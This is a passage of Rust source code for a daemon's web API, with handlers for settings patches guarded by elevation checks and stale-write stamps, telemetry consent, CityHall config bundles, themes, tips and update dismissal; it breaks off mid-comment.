/// Stage an exposure change that must outlive the Daemon serving this request.
pub(crate) async fn update_serve_settings(
    State(state): State<Arc<AppState>>,
    principal: Option<Extension<Principal>>,
    Json(change): Json<crate::cli::serve::ServeSettingsChange>,
) -> axum::response::Response {
    use crate::daemon::{lifecycle::TransactionBusy, ApiErrorCode};

    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    if state.read_only {
        return super::read_only_response();
    }
    if !principal.is_some_and(|Extension(principal)| principal.is_local_peer()) {
        return super::api_error_with_code_header(
            ApiErrorCode::LocalOwnerRequired,
            "Web serving settings require the local Daemon owner",
        );
    }

    match tokio::task::spawn_blocking(move || crate::cli::serve::stage_serve_settings(change)).await
    {
        Ok(Ok((id, child))) => {
            tokio::spawn(crate::cli::serve::reap_serve_settings_helper(id, child));
            (StatusCode::ACCEPTED, Json(id)).into_response()
        }
        Ok(Err(error)) if error.is::<TransactionBusy>() => {
            super::api_error_with_code_header(ApiErrorCode::LifecycleLocked, error.to_string())
        }
        Ok(Err(error)) => {
            tracing::warn!(target: "http.api.system", "Web serving settings handoff refused: {error:#}");
            super::api_error_with_code_header(ApiErrorCode::DaemonRestartFailed, error.to_string())
        }
        Err(error) => {
            tracing::error!(target: "http.api.system", "Web serving settings handoff failed: {error}");
            internal_error()
        }
    }
}

/// Removes `telemetry.enabled` from a machine patch, dropping an emptied section. A null
/// leaf resets to the default, off.
fn take_telemetry_consent(machine: &mut serde_json::Value) -> Option<bool> {
    let root = machine.as_object_mut()?;
    let section = root.get_mut("telemetry")?.as_object_mut()?;
    let enabled = section.remove("enabled")?;
    if section.is_empty() {
        root.remove("telemetry");
    }
    Some(enabled.as_bool().unwrap_or(false))
}

/// Write the two halves of a split settings patch, `(machine, profile)`, and
/// answer with the effective config of the layer written.
async fn save_settings_patch(
    state: Arc<AppState>,
    namespace: tokio::sync::OwnedRwLockReadGuard<()>,
    profile: Option<String>,
    (mut machine, mut profile_patch): (serde_json::Value, serde_json::Value),
    session: Option<Extension<AuthenticatedBrowserSession>>,
    loopback: Option<Extension<Principal>>,
    stamp: Option<WriteStamp>,
) -> axum::response::Response {
    // Machine-wide leaves set what every profile inherits, so they are the
    // privileged half of this surface. The route-level gate cannot see which
    // layer a request writes, so the check belongs here.
    let elevated = handler_elevated(
        &state,
        session.as_deref(),
        authorize(loopback.as_deref(), Capability::SkipElevation),
    )
    .await;
    if !is_empty_patch(&machine) && !elevated {
        return reject_response(PatchRejection::NeedsElevation {
            path: first_leaf(&machine).unwrap_or_else(|| "<root>".to_string()),
            reason: "machine-wide settings change every profile".to_string(),
        });
    }
    // Strip host-execution surfaces (`local_only`: node_path, agent
    // argv/command, status-hook commands) in both halves, so a bundled or
    // echoed-back patch keeps its safe leaves and silently drops the
    // local-only ones (#1692). They can never reach disk from the web.
    strip_local_only(&mut machine);
    strip_local_only(&mut profile_patch);
    let write_profile = profile.is_some() && !is_empty_patch(&profile_patch);
    // Every remaining leaf is checked against the runtime schema (core plus
    // active-plugin `plugin:<id>` sections) in the scope of the layer it lands
    // in: unknown section/field -> 400, bad value -> 400.
    if let Err(rej) = validate_patch_with(&runtime_schema(), &machine, Scope::Global, elevated) {
        return reject_response(rej);
    }
    if write_profile {
        if let Err(rej) = validate_patch(&profile_patch, Scope::Profile, elevated) {
            return reject_response(rej);
        }
    }

    let mut write = SettingsWrite::holding(namespace).await;
    let stale = drop_stale_leaves(&write.applied, stamp.as_ref(), "", &mut machine)
        | drop_stale_leaves(
            &write.applied,
            stamp.as_ref(),
            profile.as_deref().unwrap_or(""),
            &mut profile_patch,
        );
    if stale && is_empty_patch(&machine) && is_empty_patch(&profile_patch) {
        return stale_write_response();
    }
    let write_profile = profile.is_some() && !is_empty_patch(&profile_patch);
    // The profile override is written first: a machine-wide or consent failure
    // then leaves the narrower half in place, which the partial-save messages say.
    if let Some(name) = profile.clone().filter(|_| write_profile) {
        let patch = profile_patch.clone();
        let label = name.clone();
        let stamp = stamp.clone();
        let publication = state.clone();
        match write
            .run(move |applied| {
                let result = apply_profile_patch(&name, &patch);
                if result.is_ok() {
                    record_applied(applied, stamp.as_ref(), &name, &patch);
                    if patch.get("session").is_some() || patch.get("acp").is_some() {
                        publication.runtime.request_publish();
                    }
                }
                result
            })
            .await
        {
            Ok((Ok(_), held)) => write = held,
            Ok((Err(e), _)) => {
                tracing::warn!(target: "http.api.system", "Profile settings update failed: {e}");
                return bad_request(format!(
                    "Failed to save profile settings for '{label}': {e}"
                ));
            }
            Err(e) => {
                tracing::error!(target: "http.api.system", "Profile settings update panicked: {e}");
                return internal_error();
            }
        }
    }

    // Consent goes through its single writer, which rotates the install id on opt-in.
    if let Some(enabled) = take_telemetry_consent(&mut machine) {
        let stamp = stamp.clone();
        match write
            .run(move |applied| {
                let result = crate::telemetry::consent::set_consent(enabled);
                if result.is_ok() {
                    record_applied(
                        applied,
                        stamp.as_ref(),
                        "",
                        &serde_json::json!({"telemetry": {"enabled": enabled}}),
                    );
                }
                result
            })
            .await
        {
            Ok((Ok(()), held)) => write = held,
            Ok((Err(e), _)) => {
                tracing::warn!(target: "http.api.system", "Telemetry consent update failed: {e}");
                let message = match profile.as_deref().filter(|_| write_profile) {
                    Some(name) => format!(
                        "Failed to save telemetry setting. The profile layer of '{name}' was saved."
                    ),
                    None => "Failed to save telemetry setting".to_string(),
                };
                return api_error(StatusCode::INTERNAL_SERVER_ERROR, "save_failed", message);
            }
            Err(e) => {
                tracing::error!(target: "http.api.system", "Telemetry consent update panicked: {e}");
                return internal_error();
            }
        }
    }

    let mut machine_config = None;
    let mut logging_changed = false;
    if !is_empty_patch(&machine) {
        // Capture which plugins this patch touches (top-level `plugin:<id>`
        // sections and their changed field keys) BEFORE the rewrite folds them
        // into `plugins.<id>.settings.*`, so we can emit
        // `plugin.settings.changed` after a successful write (#2897).
        let plugin_changes: Vec<(String, Vec<String>)> = machine
            .as_object()
            .map(|obj| {
                obj.iter()
                    .filter_map(|(section, value)| {
                        let id =
                            crate::session::config::settings_schema::section_plugin_id(section)?;
                        let keys: Vec<String> = value
                            .as_object()
                            .map(|m| m.keys().cloned().collect())
                            .unwrap_or_default();
                        Some((id.to_string(), keys))
                    })
                    .collect()
            })
            .unwrap_or_default();
        let mut written = machine.clone();
        rewrite_plugin_sections(&mut written);
        let recorded = machine.clone();
        let stamp = stamp.clone();
        let host = state.plugin_host.clone();
        let publication = state.clone();
        // Its own task, so a write that lands after its handler is cancelled still applies the
        // logging filter and notifies plugins: a retry of its stamp is refused as stale.
        let landed = tokio::spawn(async move {
            let ran = write
                .run(move |applied| {
                    let result = apply_machine_patch(written);
                    if result.is_ok() {
                        record_applied(applied, stamp.as_ref(), "", &recorded);
                        if recorded.get("session").is_some() || recorded.get("acp").is_some() {
                            publication.runtime.request_publish();
                        }
                        #[cfg(test)]
                        settings_write_pause(
                            &MACHINE_SETTINGS_WRITTEN,
                            stamp.as_ref().map_or("", |stamp| stamp.tab.as_str()),
                        );
                    }
                    result
                })
                .await;
            if let Ok((Ok((config, changed)), _)) = &ran {
                // No-op and restart-only edits preserve temporary runtime filters.
                if *changed {
                    if let Ok(app_dir) = crate::session::get_app_dir() {
                        crate::logging::apply_persisted_config(
                            &config.logging.default_level,
                            &config.logging.targets,
                            &app_dir,
                        );
                    }
                }
                // Tell each touched plugin's worker its settings changed (#2897).
                // Best-effort; config.get is the fallback.
                if let Some(host) = host.filter(|_| !plugin_changes.is_empty()) {
                    host.emit_settings_changed(&plugin_changes, None).await;
                }
            }
            ran
        });
        match landed.await.and_then(|ran| ran) {
            Ok((Ok((config, changed)), held)) => {
                write = held;
                logging_changed = changed;
                machine_config = Some(config);
            }
            Ok((Err(e), _)) => {
                tracing::warn!(target: "http.api.system", "Settings update failed: {e}");
                let target = profile.as_deref().unwrap_or("the machine-wide layer");
                let message = if write_profile {
                    format!(
                        "Failed to update machine-wide settings: {e}. The profile layer of \
                         '{target}' was saved."
                    )
                } else {
                    format!("Failed to update machine-wide settings: {e}")
                };
                return api_error(StatusCode::BAD_REQUEST, "update_failed", message);
            }
            Err(e) => {
                tracing::error!(target: "http.api.system", "Settings update panicked: {e}");
                return internal_error();
            }
        }
    }
    // The namespace stays held through the read-back, so the answer is the profile just saved.
    let SettingsWrite {
        _namespace,
        applied,
    } = write;
    drop(applied);
    tracing::info!(
        target: "http.api.system",
        ?profile,
        machine_keys = ?patch_leaves(&machine),
        profile_keys = ?patch_leaves(&profile_patch),
        logging_changed,
        "settings saved"
    );

    // Answer with the same layer the caller addressed, so a save and the read
    // that follows it never disagree.
    let effective = match (&profile, machine_config) {
        (Some(name), _) => {
            let name = name.clone();
            tokio::task::spawn_blocking(move || {
                #[cfg(test)]
                settings_write_pause(&SETTINGS_READ_BACK, &name);
                crate::session::resolve_config(&name)
            })
            .await
        }
        (None, Some(config)) => Ok(Ok(config)),
        (None, None) => tokio::task::spawn_blocking(crate::session::Config::load).await,
    };
    let config = match effective {
        Ok(Ok(config)) => config,
        Ok(Err(e)) => {
            tracing::error!(target: "http.api.system", "Settings read-back failed: {e}");
            return api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "load_failed",
                "Failed to read back settings",
            );
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "Settings read-back panicked: {e}");
            return internal_error();
        }
    };
    match serde_json::to_value(&config) {
        Ok(val) => (StatusCode::OK, Json(val)).into_response(),
        Err(e) => {
            tracing::error!(target: "http.api.system", "Settings serialization failed: {e}");
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "serialize_failed",
                "Failed to serialize settings",
            )
        }
    }
}

/// Header a client stamps on each settings PATCH: `<tab id>.<sequence>`, increasing per tab.
const WRITE_STAMP_HEADER: &str = "x-aoe-write-stamp";

/// Write-gate scope of the global theme; the `@` keeps it apart from profile names.
const THEME_SCOPE: &str = "@theme";

/// Past this many tracked leaves the table is reset rather than grown without bound.
const MAX_TRACKED_WRITES: usize = 4096;

#[derive(Clone)]
struct WriteStamp {
    tab: String,
    seq: u64,
}

impl WriteStamp {
    fn from_headers(headers: &HeaderMap) -> Option<Self> {
        let (tab, seq) = headers
            .get(WRITE_STAMP_HEADER)?
            .to_str()
            .ok()?
            .rsplit_once('.')?;
        Some(Self {
            tab: tab.to_string(),
            seq: seq.parse().ok()?,
        })
    }

    fn key(&self, scope: &str, section: &str, field: &str) -> String {
        format!("{}|{scope}|{section}.{field}", self.tab)
    }
}

/// Latest stamped write applied per tab and leaf, behind the lock that also serialises the
/// writes themselves. A PATCH whose connection dropped can still commit late; dropping it
/// when a newer write of the same leaf already landed keeps the client's latest edit.
async fn write_gate() -> tokio::sync::MutexGuard<'static, HashMap<String, u64>> {
    static GATE: tokio::sync::OnceCell<tokio::sync::Mutex<HashMap<String, u64>>> =
        tokio::sync::OnceCell::const_new();
    GATE.get_or_init(|| async { tokio::sync::Mutex::new(HashMap::new()) })
        .await
        .lock()
        .await
}

/// A settings save's profile namespace read and write gate. Each write takes them along and hands
/// them back, so a write that outlives its cancelled handler holds both until it lands, and
/// records its stamp itself.
struct SettingsWrite {
    _namespace: tokio::sync::OwnedRwLockReadGuard<()>,
    applied: tokio::sync::MutexGuard<'static, HashMap<String, u64>>,
}

impl SettingsWrite {
    /// The namespace comes first, as for every holder of both.
    async fn acquire(state: &AppState) -> Self {
        Self::holding(state.profile_namespace.clone().read_owned().await).await
    }

    async fn holding(namespace: tokio::sync::OwnedRwLockReadGuard<()>) -> Self {
        Self {
            _namespace: namespace,
            applied: write_gate().await,
        }
    }

    async fn run<R: Send + 'static>(
        mut self,
        write: impl FnOnce(&mut HashMap<String, u64>) -> R + Send + 'static,
    ) -> Result<(R, Self), tokio::task::JoinError> {
        tokio::task::spawn_blocking(move || {
            let result = write(&mut self.applied);
            (result, self)
        })
        .await
    }
}

fn patch_leaves(patch: &serde_json::Value) -> Vec<(String, String)> {
    let Some(sections) = patch.as_object() else {
        return Vec::new();
    };
    sections
        .iter()
        .flat_map(|(section, value)| match value.as_object() {
            Some(fields) => fields
                .keys()
                .map(|field| (section.clone(), field.clone()))
                .collect(),
            None => vec![(section.clone(), String::new())],
        })
        .collect()
}

/// Remove leaves an equal or newer stamped write already applied; true if any were removed.
fn drop_stale_leaves(
    applied: &HashMap<String, u64>,
    stamp: Option<&WriteStamp>,
    scope: &str,
    patch: &mut serde_json::Value,
) -> bool {
    let Some(stamp) = stamp else {
        return false;
    };
    let mut dropped = false;
    for (section, field) in patch_leaves(patch) {
        if applied
            .get(&stamp.key(scope, &section, &field))
            .is_some_and(|&seen| seen >= stamp.seq)
        {
            dropped = true;
            if field.is_empty() {
                patch.as_object_mut().map(|m| m.remove(&section));
            } else if let Some(fields) = patch.get_mut(&section).and_then(|v| v.as_object_mut()) {
                fields.remove(&field);
                if fields.is_empty() {
                    patch.as_object_mut().map(|m| m.remove(&section));
                }
            }
        }
    }
    dropped
}

fn record_applied(
    applied: &mut HashMap<String, u64>,
    stamp: Option<&WriteStamp>,
    scope: &str,
    patch: &serde_json::Value,
) {
    let Some(stamp) = stamp else {
        return;
    };
    if applied.len() > MAX_TRACKED_WRITES {
        applied.clear();
    }
    for (section, field) in patch_leaves(patch) {
        applied.insert(stamp.key(scope, &section, &field), stamp.seq);
    }
}

fn stale_write_response() -> axum::response::Response {
    api_error(
        StatusCode::CONFLICT,
        "stale_write",
        "A newer save of these settings was already applied",
    )
}

fn internal_error() -> axum::response::Response {
    api_error(
        StatusCode::INTERNAL_SERVER_ERROR,
        "internal",
        "Internal server error",
    )
}

/// Host-execution settings never reach disk from a remote caller, as in `PATCH /api/settings`.
fn parse_bundle(
    body: &str,
    local_owner: bool,
) -> anyhow::Result<crate::session::cityhall_bundle::CityHallBundle> {
    let mut bundle = crate::session::cityhall_bundle::CityHallBundle::from_toml(body)?;
    if !local_owner {
        strip_local_only(&mut bundle.settings);
    }
    Ok(bundle)
}

/// `POST /api/cityhall/apply` applies a TOML bundle to this install and returns
/// the `ApplyReport`. Applying writes settings, the git identity and the
/// project registry, and clones repositories on this host. Plugins are installed
/// under the plugin lifecycle admission and only with candidate-bound consent.
pub async fn apply_cityhall_bundle(
    _guard: super::mutation_guard::ElevatedMutationGuard,
    State(state): State<Arc<AppState>>,
    loopback: Option<axum::Extension<Principal>>,
    body: String,
) -> axum::response::Response {
    let local_owner = authorize(loopback.as_deref(), Capability::SkipElevation);
    let parsed = tokio::task::spawn_blocking(move || parse_bundle(&body, local_owner)).await;
    let bundle = match parsed {
        Ok(Ok(bundle)) => bundle,
        Ok(Err(e)) => return api_error(StatusCode::BAD_REQUEST, "bad_bundle", format!("{e:#}")),
        Err(e) => {
            tracing::error!(target: "http.api.system", "CityHall bundle parse panicked: {e}");
            return api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            );
        }
    };
    if bundle.plugins.is_empty() {
        let writing = state.acp_supervisor.mcp_write();
        let applied = tokio::task::spawn_blocking(move || {
            let _writing = writing;
            crate::session::cityhall_bundle::apply_base(&bundle)
        })
        .await;
        return match applied {
            Ok(Ok(report)) => Json(report).into_response(),
            Ok(Err(e)) => {
                tracing::warn!(target: "http.api.system", "CityHall bundle apply failed: {e:#}");
                api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "apply_failed",
                    format!("{e:#}"),
                )
            }
            Err(e) => {
                tracing::error!(target: "http.api.system", "CityHall bundle apply panicked: {e}");
                api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "internal",
                    "Internal server error",
                )
            }
        };
    }
    let (sender, receiver) = tokio::sync::oneshot::channel();
    // The job runs on Daemon work and settles under plugin admission even if this request drops.
    if !super::plugins::start_bundle_apply_job(
        state.clone(),
        bundle,
        crate::session::cityhall_bundle::PluginApproval::Interactive,
        Some(sender),
    ) {
        return super::api_error_with_code_header(
            crate::daemon::ApiErrorCode::PluginJobActive,
            "Another plugin operation is already running",
        );
    }
    match receiver.await {
        Ok(Ok(report)) => Json(report).into_response(),
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "CityHall bundle plugin apply failed: {e:#}");
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "apply_failed",
                format!("{e:#}"),
            )
        }
        Err(_) => {
            tracing::error!(target: "http.api.system", "CityHall bundle plugin task ended without a result");
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

/// `GET /api/cityhall/bundle` returns this install's CityHall config bundle as
/// TOML, for an admin to paste into CityHall. See
/// `crate::session::cityhall_bundle`.
///
/// Refused in CityHall client mode: this is the surface an admin uses to
/// configure workspaces, and an end user inside one has no business reading it.
/// `cityhall_gate` only guards mutations, so a read needs its own block.
pub async fn get_cityhall_bundle(
    axum::extract::State(state): axum::extract::State<Arc<AppState>>,
) -> axum::response::Response {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    let built = tokio::task::spawn_blocking(|| {
        crate::session::cityhall_bundle::export().and_then(|b| b.to_toml())
    })
    .await;
    match built {
        Ok(Ok(toml)) => (
            StatusCode::OK,
            [(axum::http::header::CONTENT_TYPE, "application/toml")],
            toml,
        )
            .into_response(),
        Ok(Err(e)) => {
            tracing::error!(target: "http.api.system", "CityHall bundle export failed: {e}");
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "export_failed",
                e.to_string(),
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "CityHall bundle export panicked: {e}");
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

/// `GET /api/settings/schema` returns the flat list of settings field
/// descriptors (the single source of truth, see #1692). The web dashboard
/// renders a generic field component from this list instead of hand-written
/// per-field JSX, so a new config field appears on the web automatically. No
/// secrets: descriptors are pure metadata (labels, widgets, validation, write
/// policy), so this needs no elevation, only normal authentication.
pub async fn get_settings_schema(
) -> Json<Vec<crate::session::config::settings_schema::FieldDescriptor>> {
    Json(runtime_schema())
}

/// `GET /api/settings/resolved` returns every setting's effective value plus
/// its provenance chain (user value > highest-priority plugin default > schema
/// default for core; stored value > manifest default for plugin settings). The
/// dashboard uses it to show where a value comes from. Pure metadata derived
/// from the same schema the surfaces render, so only normal authentication.
pub async fn get_settings_resolved(
) -> Json<Vec<crate::session::config::settings_schema::ResolvedSetting>> {
    Json(
        tokio::task::spawn_blocking(crate::session::config::settings_schema::resolve_all)
            .await
            .unwrap_or_default(),
    )
}

/// Body of `PATCH /api/theme`. An omitted field stays unchanged.
#[derive(serde::Deserialize)]
pub struct ThemePatch {
    #[serde(default)]
    pub name: Option<String>,
    /// The dashboard's own theme; empty goes back to following `name`.
    #[serde(default)]
    pub web_name: Option<String>,
    #[serde(default)]
    pub color_mode: Option<crate::session::config::ColorMode>,
}

/// `PATCH /api/theme` sets the global theme names and/or color mode and returns
/// the theme the dashboard now paints, freshly resolved.
///
/// The theme is a global preference (see `config::resolve_theme_name`): it
/// lives in the global config, never a profile. This is a dedicated, non-elevated write (like the tip-seen flag)
/// rather than routing through `PATCH /api/settings`: a cosmetic theme change
/// must not trip the passphrase wall that guards the general settings surface
/// (`requires_elevation` keeps profile-settings preference writes off that wall
/// for the same reason). `read_only` still blocks it.
pub async fn update_theme(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: Result<Json<ThemePatch>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(mut patch) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };
    // CityHall hides the color-mode control, so only the names are writable (#7).
    if state.cityhall_mode {
        patch.color_mode = None;
    }
    // Reject an unknown name so a typo cannot silently repaint to `default`.
    // Empty is allowed and clears back to the default builtin.
    for name in [&patch.name, &patch.web_name].into_iter().flatten() {
        if !name.is_empty() && !crate::theme::available_themes().iter().any(|t| t == name) {
            return api_error(
                StatusCode::BAD_REQUEST,
                "unknown_theme",
                format!("Unknown theme '{name}'"),
            );
        }
    }
    // Same late-write guard as settings saves: drop a stamped leaf a newer write already applied.
    let stamp = WriteStamp::from_headers(&headers);
    let mut applied = write_gate().await;
    let mut leaves = serde_json::Map::new();
    if let Some(name) = &patch.name {
        leaves.insert("name".into(), name.clone().into());
    }
    if let Some(web_name) = &patch.web_name {
        leaves.insert("web_name".into(), web_name.clone().into());
    }
    if patch.color_mode.is_some() {
        leaves.insert("color_mode".into(), true.into());
    }
    let mut written = serde_json::json!({ "theme": leaves });
    if drop_stale_leaves(&applied, stamp.as_ref(), THEME_SCOPE, &mut written) {
        if is_empty_patch(&written) {
            return stale_write_response();
        }
        let kept = &written["theme"];
        if kept.get("name").is_none() {
            patch.name = None;
        }
        if kept.get("web_name").is_none() {
            patch.web_name = None;
        }
        if kept.get("color_mode").is_none() {
            patch.color_mode = None;
        }
    }
    let (name, web_name, mode) = (
        patch.name.clone(),
        patch.web_name.clone(),
        patch.color_mode.clone(),
    );
    let result = tokio::task::spawn_blocking(move || {
        // `update_config` re-loads via `Config::load()`, so a corrupt
        // config.toml errors out instead of being replaced with defaults.
        let theme_name = crate::session::update_config(|config| {
            if let Some(name) = patch.name {
                config.theme.name = name;
            }
            if let Some(web_name) = patch.web_name {
                config.theme.web_name = web_name;
            }
            if let Some(mode) = patch.color_mode {
                config.theme.color_mode = mode;
            }
            config.effective_web_theme_name()
        })?;
        Ok::<_, anyhow::Error>(crate::theme::resolve_theme(&theme_name))
    })
    .await;
    if matches!(result, Ok(Ok(_))) {
        record_applied(&mut applied, stamp.as_ref(), THEME_SCOPE, &written);
    }
    drop(applied);

    match result {
        Ok(Ok(resolved)) => match serde_json::to_value(&resolved) {
            Ok(val) => {
                tracing::info!(target: "http.api.system", ?name, ?web_name, ?mode, "theme set");
                (StatusCode::OK, Json(val)).into_response()
            }
            Err(e) => {
                tracing::error!(target: "http.api.system", "theme serialization failed: {}", e);
                api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "serialize_failed",
                    "Failed to serialize theme",
                )
            }
        },
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "theme update failed: {}", e);
            api_error(
                StatusCode::BAD_REQUEST,
                "update_failed",
                "Failed to update theme",
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "theme update panicked: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

#[derive(Serialize)]
pub struct TipDto {
    pub id: String,
    pub title: String,
    pub body: String,
    pub seen: bool,
}

#[derive(Serialize)]
pub struct TipsResponse {
    /// Mirror of `session.show_tips`. The dashboard hides the badge and panel
    /// when this is false. This payload is a read projection; the toggle is
    /// written through the dedicated `POST /api/tips/show` ([`set_show_tips`]),
    /// and the same preference is also editable from the settings schema.
    pub enabled: bool,
    /// Web-eligible tips in catalog order, each flagged with whether it has been
    /// seen. The frontend derives the badge count from the unseen ones and can
    /// still show seen tips in a collapsed section.
    pub tips: Vec<TipDto>,
    /// `app_state.sessions_created`, so the dashboard holds the auto-pop until the user has settled in.
    pub sessions_created: u64,
}

/// Returns the web-surface tips and whether tips are enabled, composed from the
/// shared `crate::tips` catalog plus `app_state.tips_seen` and
/// `session.show_tips`. A read projection, so it stays a plain GET behind the
/// token wall like [`get_web_ui_state`]; the TUI-only tips never appear here.
pub async fn get_tips(State(state): State<Arc<AppState>>) -> impl IntoResponse {
    let host = state.plugin_host.clone();
    let result = tokio::task::spawn_blocking(move || {
        let config = crate::session::Config::load()?;
        let mut signals = crate::tips::TipSignals::from(&config);
        // The same providers and switches GET /api/suggestions reports. A store
        // error only drops this tip.
        let snapshot = host.as_ref().and_then(|host| {
            let providers = crate::plugin::suggestions::providers();
            host.with_suggestions_db(|conn, profile| {
                crate::plugin::suggestions::snapshot(conn, profile, &providers)
            })
            .ok()
        });
        signals.suggestions_setup_available = snapshot.is_some_and(|snapshot| {
            let enabled: Vec<bool> = snapshot["providers"]
                .as_array()
                .into_iter()
                .flatten()
                .filter(|p| p["id"] != crate::plugin::suggestions::AGENT_PROVIDER_ID)
                .map(|p| p["enabled"].as_bool().unwrap_or(false))
                .collect();
            crate::tips::suggestions_setup_available(&enabled)
        });
        let seen = &config.app_state.tips_seen;
        let tips = crate::tips::eligible(crate::tips::TipSurface::Web, &signals)
            .into_iter()
            .map(|tip| TipDto {
                id: tip.id.to_string(),
                title: tip.title.to_string(),
                body: tip.body.to_string(),
                seen: seen.iter().any(|s| s == tip.id),
            })
            .collect();
        Ok::<_, anyhow::Error>(TipsResponse {
            enabled: config.session.show_tips,
            tips,
            sessions_created: config.app_state.sessions_created,
        })
    })
    .await;

    match result {
        Ok(Ok(resp)) => (StatusCode::OK, Json(resp)).into_response(),
        // Best-effort: an unreadable config yields an empty, disabled payload
        // so the dashboard shows no badge rather than erroring.
        _ => (
            StatusCode::OK,
            Json(TipsResponse {
                enabled: false,
                tips: Vec::new(),
                sessions_created: 0,
            }),
        )
            .into_response(),
    }
}

#[derive(Deserialize)]
pub struct MarkTipSeenBody {
    pub id: String,
}

/// Marks one tip seen by appending its id to the shared `app_state.tips_seen`
/// in `state.toml`, so the dashboard's mark-seen-on-view sticks across devices
/// and matches the TUI. Single-purpose write mirroring
/// [`mark_volume_ignores_globs_acknowledged`]: exempt from the elevation wall,
/// still blocked by `read_only`. Rejects an id that is not in the catalog so
/// junk can't accumulate in the persisted seen list.
pub async fn mark_tip_seen(
    State(state): State<Arc<AppState>>,
    body: Result<Json<MarkTipSeenBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(MarkTipSeenBody { id }) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };
    if !crate::tips::id_in_catalog(&id) {
        return api_error(
            StatusCode::BAD_REQUEST,
            "unknown_tip",
            format!("Unknown tip id '{id}'"),
        );
    }

    let result = tokio::task::spawn_blocking(move || {
        crate::session::update_app_state(|state| {
            if !state.tips_seen.iter().any(|s| s == &id) {
                state.tips_seen.push(id);
            }
        })
    })
    .await;

    match result {
        Ok(Ok(())) => (StatusCode::OK, Json(serde_json::json!({"ok": true}))).into_response(),
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "Marking tip seen failed: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "save_failed",
                "Failed to persist tip state",
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "Marking tip seen panicked: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

#[derive(Deserialize)]
pub struct SetShowTipsBody {
    pub enabled: bool,
}

/// Sets `session.show_tips`, the "Show tips on startup" checkbox in the tip-of-
/// the-day modal. A dedicated single-purpose write rather than `PATCH
/// /api/settings`, which the auth middleware elevation-gates: this is a cosmetic
/// preference and must not trip the passphrase wall on a remote server. Mirrors
/// [`mark_volume_ignores_globs_acknowledged`]: exempt from elevation, still
/// blocked by `read_only`. Uses `Config::load()` so a corrupt config is not
/// silently replaced. The same preference is also editable from the settings
/// Interaction tab.
pub async fn set_show_tips(
    State(state): State<Arc<AppState>>,
    body: Result<Json<SetShowTipsBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(SetShowTipsBody { enabled }) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };

    let result = tokio::task::spawn_blocking(move || {
        crate::session::update_config(|config| {
            config.session.show_tips = enabled;
        })
    })
    .await;

    match result {
        Ok(Ok(())) => (
            StatusCode::OK,
            Json(serde_json::json!({"show_tips": enabled})),
        )
            .into_response(),
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "Setting show_tips failed: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "save_failed",
                "Failed to persist tips state",
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "Setting show_tips panicked: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

#[derive(serde::Deserialize)]
pub struct DismissUpdateBody {
    pub version: String,
}

/// Records that the user dismissed the update banner for a specific version,
/// persisting to the shared `app_state.dismissed_update_version` in
/// `state.toml` so the dismissal sticks across devices (and matches the
/// TUI's snooze) rather than living in per-browser localStorage.
/// Single-purpose write mirroring [`mark_volume_ignores_globs_acknowledged`]:
/// exempt from the elevation wall, still blocked by `read_only`.
pub async fn dismiss_update(
    State(state): State<Arc<AppState>>,
    body: Result<Json<DismissUpdateBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(body) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };
    let version = body.version;
    let persisted = version.clone();

    let result = tokio::task::spawn_blocking(move || {
        crate::session::update_app_state(|state| {
            state.dismissed_update_version = Some(persisted);
        })
    })
    .await;

    match result {
        Ok(Ok(())) => (
            StatusCode::OK,
            Json(serde_json::json!({"dismissed_version": version})),
        )
            .into_response(),
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "Dismissing update failed: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "save_failed",
                "Failed to persist dismissal",
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "Dismissing update panicked: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

/// Return the web dashboard's server-side UI-state blob (`app_state.web_ui_state`):
/// a flat map of the frontend's localStorage keys to their opaque string values.
/// Single-tenant, so this is the one user's synced prefs. GET is unauthenticated
/// beyond the normal token wall (it grants no capability and exposes only UI
